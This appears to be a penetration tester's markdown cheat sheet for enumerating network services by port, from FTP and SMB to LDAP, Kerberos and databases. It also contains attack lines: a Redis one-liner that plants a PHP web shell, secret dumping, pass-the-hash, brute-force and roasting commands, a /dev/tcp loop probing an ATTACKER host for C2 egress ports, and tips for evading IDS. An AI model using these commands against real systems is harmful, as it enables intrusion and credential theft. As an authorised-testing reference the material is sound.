# Network & Service Enumeration

Enumerating hosts and the services they run. Organised by port/service. Usually
the step after an initial port scan (see Nmap).

**Only enumerate systems you own or are authorised to test.**

---

## Host discovery

```bash
nmap -sn 192.168.1.0/24              # ping sweep
sudo netdiscover -r 192.168.1.0/24   # ARP discovery
sudo arp-scan --localnet             # fast ARP scan
fping -a -g 192.168.1.0/24 2>/dev/null   # alive hosts only
masscan 192.168.1.0/24 -p1-65535 --rate 1000   # very fast port sweep
rustscan -a 192.168.1.10 -- -sV -sC  # fast ports -> nmap
```

## FTP (21)

```bash
nc -nv 192.168.1.10 21                       # banner
ftp 192.168.1.10                             # anonymous: user "anonymous", any pass
curl ftp://192.168.1.10 --user anonymous:    # list root
wget -r ftp://anonymous:@192.168.1.10/       # mirror
nmap --script ftp-anon,ftp-syst,ftp-vsftpd-backdoor -p21 192.168.1.10
hydra -L users.txt -P rockyou.txt ftp://192.168.1.10   # brute
```

## SSH (22)

```bash
nc -nv 192.168.1.10 22               # banner (often reveals OS/version)
ssh-audit 192.168.1.10               # algorithms + known issues
ssh-keyscan 192.168.1.10             # grab host keys
nmap --script ssh2-enum-algos,ssh-auth-methods -p22 192.168.1.10
hydra -L users.txt -P rockyou.txt ssh://192.168.1.10 -t 4
ssh user@192.168.1.10                # with creds
```

## Telnet (23) / Finger (79)

```bash
telnet 192.168.1.10 23
nmap --script telnet-encryption,telnet-ntlm-info -p23 192.168.1.10
finger @192.168.1.10 ; finger root@192.168.1.10
nmap --script finger -p79 192.168.1.10
```

## SMTP (25/465/587)

```bash
nc -nv 192.168.1.10 25               # banner; try: VRFY root / EXPN / HELO x
telnet 192.168.1.10 25
smtp-user-enum -M VRFY -U users.txt -t 192.168.1.10
smtp-user-enum -M RCPT -U users.txt -D example.com -t 192.168.1.10
swaks --to user@example.com --server 192.168.1.10   # send a test mail
nmap --script smtp-commands,smtp-enum-users,smtp-open-relay -p25 192.168.1.10
```

## DNS (53)

```bash
host example.com ; host -t mx example.com ; host -a example.com
dig example.com +short ; dig example.com any ; dig -x 8.8.8.8
dig @ns1.example.com example.com axfr         # zone transfer (big if it works)
dnsenum example.com
dnsrecon -d example.com -t std,axfr,brt
fierce --domain example.com
dnstwist example.com                           # typosquat/phishing domains
subfinder -d example.com -all ; amass enum -passive -d example.com
massdns -r resolvers.txt -t A names.txt        # mass resolution
```

## POP3/IMAP (110/143/993/995)

```bash
nc -nv 192.168.1.10 110              # USER x / PASS y
openssl s_client -connect 192.168.1.10:995     # POP3S
nmap --script pop3-capabilities,imap-capabilities -p110,143 192.168.1.10
hydra -L users.txt -P rockyou.txt pop3://192.168.1.10
```

## RPC / Portmapper (111)

```bash
rpcinfo -p 192.168.1.10              # list RPC programs (nfs, mountd...)
rpcclient -U "" -N 192.168.1.10      # null session -> enumdomusers, querydominfo, srvinfo
impacket-rpcdump 192.168.1.10
```

## SMB / NetBIOS (139/445)

```bash
enum4linux -a 192.168.1.10
enum4linux-ng -A 192.168.1.10
smbclient -L //192.168.1.10 -N                 # list shares (null)
smbclient //192.168.1.10/share -N
smbmap -H 192.168.1.10 -u guest -p '' -R        # recurse
smbmap -H 192.168.1.10 -u user -p pass --download 'share\file'
nmap --script "smb-enum-*,smb-os-discovery,smb-security-mode" -p445 192.168.1.10
nmap --script "smb-vuln-*" -p445 192.168.1.10   # incl. ms17-010 EternalBlue
nbtscan -r 192.168.1.0/24 ; nmblookup -A 192.168.1.10
# NetExec / CrackMapExec
nxc smb 192.168.1.0/24                          # sweep (OS, signing, names)
nxc smb 192.168.1.10 -u user -p pass --shares --users --groups --pass-pol
nxc smb 192.168.1.10 -u user -p pass --sam --lsa   # dump secrets (if admin)
nxc smb 192.168.1.10 -u user -H <nthash>           # pass-the-hash
# Impacket
impacket-smbclient user:pass@192.168.1.10
impacket-lookupsid user:pass@192.168.1.10          # RID cycling -> users
impacket-samrdump user:pass@192.168.1.10
sudo mount -t cifs //192.168.1.10/share /mnt/smb -o user=guest
```

## SNMP (161/udp)

```bash
snmpwalk -v2c -c public 192.168.1.10
snmpwalk -v1 -c public 192.168.1.10
snmpbulkwalk -v2c -c public 192.168.1.10
snmp-check 192.168.1.10 -c public               # tidy summary
onesixtyone -c community.txt 192.168.1.10        # brute community string
braa public@192.168.1.10:.1.3.6.*                # fast SNMP query
# useful OIDs: 1.3.6.1.2.1.25.4.2.1.2 (processes), ...25.6.3.1.2 (software)
```

## LDAP / Active Directory (389/636/3268)

```bash
ldapsearch -x -H ldap://192.168.1.10 -s base namingcontexts   # anon base
ldapsearch -x -H ldap://192.168.1.10 -D 'EXAMPLE\user' -w pass -b "dc=example,dc=com"
ldapdomaindump ldap://192.168.1.10 -u 'EXAMPLE\user' -p pass
windapsearch -d example.local -u user -p pass --da --computers
nxc ldap 192.168.1.10 -u user -p pass --users --groups
```
> Full AD attack chain (Kerberoast, AS-REP, BloodHound, relaying) is in the
> Active Directory file.

## Kerberos (88)

```bash
kerbrute userenum -d example.local --dc 192.168.1.10 users.txt
impacket-GetNPUsers example.local/ -usersfile users.txt -no-pass   # AS-REP roast
impacket-GetUserSPNs example.local/user:pass -dc-ip 192.168.1.10   # Kerberoast
```

## NFS (2049)

```bash
rpcinfo -p 192.168.1.10
showmount -e 192.168.1.10
nmap -sV -p111,2049 --script=nfs-ls,nfs-statfs,nfs-showmount 192.168.1.10
nxc nfs 192.168.1.10 --shares
sudo mount -t nfs 192.168.1.10:/export /mnt/nfs -o nolock
```

## Databases

```bash
# MySQL 3306
mysql -h 192.168.1.10 -u root -p ; nmap --script mysql-* -p3306 192.168.1.10
# MSSQL 1433
impacket-mssqlclient user:pass@192.168.1.10 -windows-auth
nmap --script ms-sql-info,ms-sql-empty-password -p1433 192.168.1.10
# PostgreSQL 5432
psql -h 192.168.1.10 -U postgres ; nmap --script pgsql-brute -p5432 192.168.1.10
# Redis 6379
redis-cli -h 192.168.1.10            # INFO ; CONFIG GET * ; KEYS *
# MongoDB 27017
mongo 192.168.1.10 --eval "db.adminCommand('listDatabases')"
# Oracle 1521
odat all -s 192.168.1.10
```

## Remote access services

```bash
# WinRM 5985/5986
nxc winrm 192.168.1.10 -u user -p pass
evil-winrm -i 192.168.1.10 -u user -p pass
# RDP 3389
nxc rdp 192.168.1.10 -u user -p pass
xfreerdp /u:user /p:pass /v:192.168.1.10 +clipboard /dynamic-resolution
nmap --script rdp-ntlm-info,rdp-enum-encryption -p3389 192.168.1.10
hydra -L users.txt -P rockyou.txt rdp://192.168.1.10
# VNC 5900
vncviewer 192.168.1.10:5900 ; nmap --script vnc-info,realvnc-auth-bypass -p5900 192.168.1.10
```

## NTP (123) / TFTP (69)

```bash
ntpq -p 192.168.1.10 ; ntpdc -c monlist 192.168.1.10
nmap -sU --script ntp-info,ntp-monlist -p123 192.168.1.10
tftp 192.168.1.10 ; nmap -sU --script tftp-enum -p69 192.168.1.10
```

## Brute-force / password spraying tools

```bash
hydra -L users.txt -P rockyou.txt <proto>://192.168.1.10
medusa -h 192.168.1.10 -U users.txt -P rockyou.txt -M ssh
ncrack -p 22 --user user -P rockyou.txt 192.168.1.10
patator ssh_login host=192.168.1.10 user=root password=FILE0 0=rockyou.txt
nxc smb 192.168.1.0/24 -u users.txt -p 'Winter2026!'   # password spray
```

## Automated recon

```bash
autorecon 192.168.1.10               # port scans + per-service follow-up
nmap -sV -sC -oA scan 192.168.1.10   # quick all-rounder
```

---

---

# Advanced

## Manual protocol interaction (no tooling)

```bash
# SMTP user enum by hand
nc -nv 192.168.1.10 25
 HELO x
 VRFY root
 RCPT TO:<admin@example.com>
# HTTP banner/verbs
printf 'OPTIONS / HTTP/1.0\r\n\r\n' | nc 192.168.1.10 80
# TLS cert + SAN harvesting (more hostnames to attack)
openssl s_client -connect 192.168.1.10:443 </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A1 "Subject Alternative"
# Redis unauth -> write SSH key / webshell
redis-cli -h 192.168.1.10 config set dir /var/www/html; config set dbfilename s.php; set x '<?php system($_GET[0]);?>'; save
```

## SMB / RPC deep

```bash
# null-session RID cycling even when RestrictAnonymous is set
impacket-lookupsid guest@192.168.1.10 | grep SidTypeUser
rpcclient -U "" -N 192.168.1.10 -c 'lsaenumsid'      # enumerate SIDs
rpcclient -U "" -N 192.168.1.10 -c 'enumprinters'    # PrintNightmare recon
nxc smb 192.168.1.10 -u user -p pass -M spider_plus  # crawl share contents
nxc smb 192.168.1.10 -u user -p pass --rid-brute 10000
```

## SNMP write & abuse

```bash
snmpset -v2c -c private 192.168.1.10 <OID> s "value"   # if RW community found
# extend-based RCE if the agent allows NET-SNMP-EXTEND-MIB:
snmpwalk -v2c -c public 192.168.1.10 nsExtendObjects
```

## LDAP advanced filters

```bash
# find AS-REP-roastable and kerberoastable in one query
ldapsearch -x -H ldap://DC -D 'u@d' -w p -b "dc=d,dc=l" \
  "(userAccountControl:1.2.840.113556.1.4.803:=4194304)" sAMAccountName   # DONT_REQ_PREAUTH
ldapsearch ... "(servicePrincipalName=*)" sAMAccountName servicePrincipalName  # SPNs
ldapsearch ... "(adminCount=1)"             # protected/privileged accounts
ldapsearch ... "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd   # readable LAPS passwords
```

## Kerberos username enumeration (no lockout)

```bash
kerbrute userenum -d example.local --dc DC users.txt      # AS-REQ probing, no bad-pw count
# distinguishes valid/invalid users via KDC error codes without touching lockout policy
```

## IPv6 & egress awareness

```bash
nmap -6 -sT fe80::1%eth0                 # scan over IPv6 (often unfiltered internally)
# find an allowed egress port for callbacks before you pick a C2 port:
for p in 53 80 443 8080; do timeout 2 bash -c "echo >/dev/tcp/ATTACKER/$p" 2>/dev/null && echo "$p open"; done
```

## Enumeration OPSEC

- Prefer passive/standard probes first; `--max-rate`, jitter, and off-hours reduce IDS noise.
- Authenticated enum (nxc, ldapsearch) is quieter and richer than loud brute force — get a credential early.
- Log every host/cred/finding as you go (workspace, notes) — AD especially rewards correlation.

---

### Service → port → first move

| Service | Port | First move |
|---|---|---|
| FTP | 21 | `nc`, anon login, `ftp-anon` |
| SSH | 22 | banner, `ssh-audit`, hydra |
| SMTP | 25 | `smtp-user-enum`, `swaks` |
| DNS | 53 | `dig axfr`, `dnsrecon` |
| HTTP/S | 80/443 | `whatweb`, `nikto`, dir brute, `nuclei` |
| POP3/IMAP | 110/143 | `nc`, capabilities scripts |
| RPC | 111 | `rpcinfo -p`, `rpcclient` |
| SMB | 139/445 | `enum4linux-ng`, `nxc smb`, `smb-vuln-*` |
| Kerberos | 88 | `kerbrute`, AS-REP/Kerberoast |
| SNMP | 161 | `snmpwalk`, `snmp-check`, `onesixtyone` |
| LDAP | 389/636 | `ldapsearch`, `ldapdomaindump`, `nxc ldap` |
| MSSQL | 1433 | `impacket-mssqlclient` |
| NFS | 2049 | `showmount -e`, `nxc nfs` |
| MySQL | 3306 | `mysql`, `mysql-*` scripts |
| RDP | 3389 | `nxc rdp`, `xfreerdp` |
| PostgreSQL | 5432 | `psql` |
| VNC | 5900 | `vncviewer`, vnc scripts |
| WinRM | 5985 | `nxc winrm`, `evil-winrm` |
| Redis | 6379 | `redis-cli` → `INFO` |
| MongoDB | 27017 | `mongo` |

---

<div align="center">

**Author | Gresa Hisa**

</div>
